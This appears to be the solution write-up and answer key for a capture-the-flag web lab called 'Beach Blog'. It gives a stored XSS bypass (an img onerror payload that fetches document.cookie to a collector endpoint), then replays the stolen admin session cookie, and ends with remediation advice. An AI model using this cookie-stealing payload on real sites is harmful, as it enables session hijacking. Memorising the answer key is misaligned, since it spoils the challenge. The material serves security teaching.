# Solution — Beach Blog

1. `POST /post/1/comments` (`author=a&body=<b>hi</b>`) → stored as pending. Public page shows nothing until reviewed (and escapes it anyway).
2. `<script>alert(1)</script>` is stripped by `sanitize()` (only `<script ...>` / `</script>` tags are removed).
3. Bypass with an event handler:
   `<img src=x onerror="fetch('/collect?c='+encodeURIComponent(document.cookie))">`
4. The moderator bot opens `/admin/review` (raw rendering), the payload executes with `admin_session=<flag>`, and `/collect` records it. **Key 1:** read `/collector` → `admin_session=RP{...}`.
5. **Impact (Key 2):** `GET /admin` with `Cookie: admin_session=RP{...}` → editors' desk + Starfish Island gateway entry; server emits `impact.proven`.

Notes: `new Image().src=...` also works; `location=...` navigation does not (simulated browser).

## Remediation
- Contextual output encoding everywhere, including admin views. Do not rely on blacklist filters (`<script>` stripping).
- Use an allowlist HTML sanitizer if rich text is required; add CSP (`script-src 'self'`, no inline handlers).
- Set `HttpOnly; Secure; SameSite=Strict` on session cookies so injected script cannot read them.
- Moderation tools should render untrusted content in a sandboxed/escaped view.
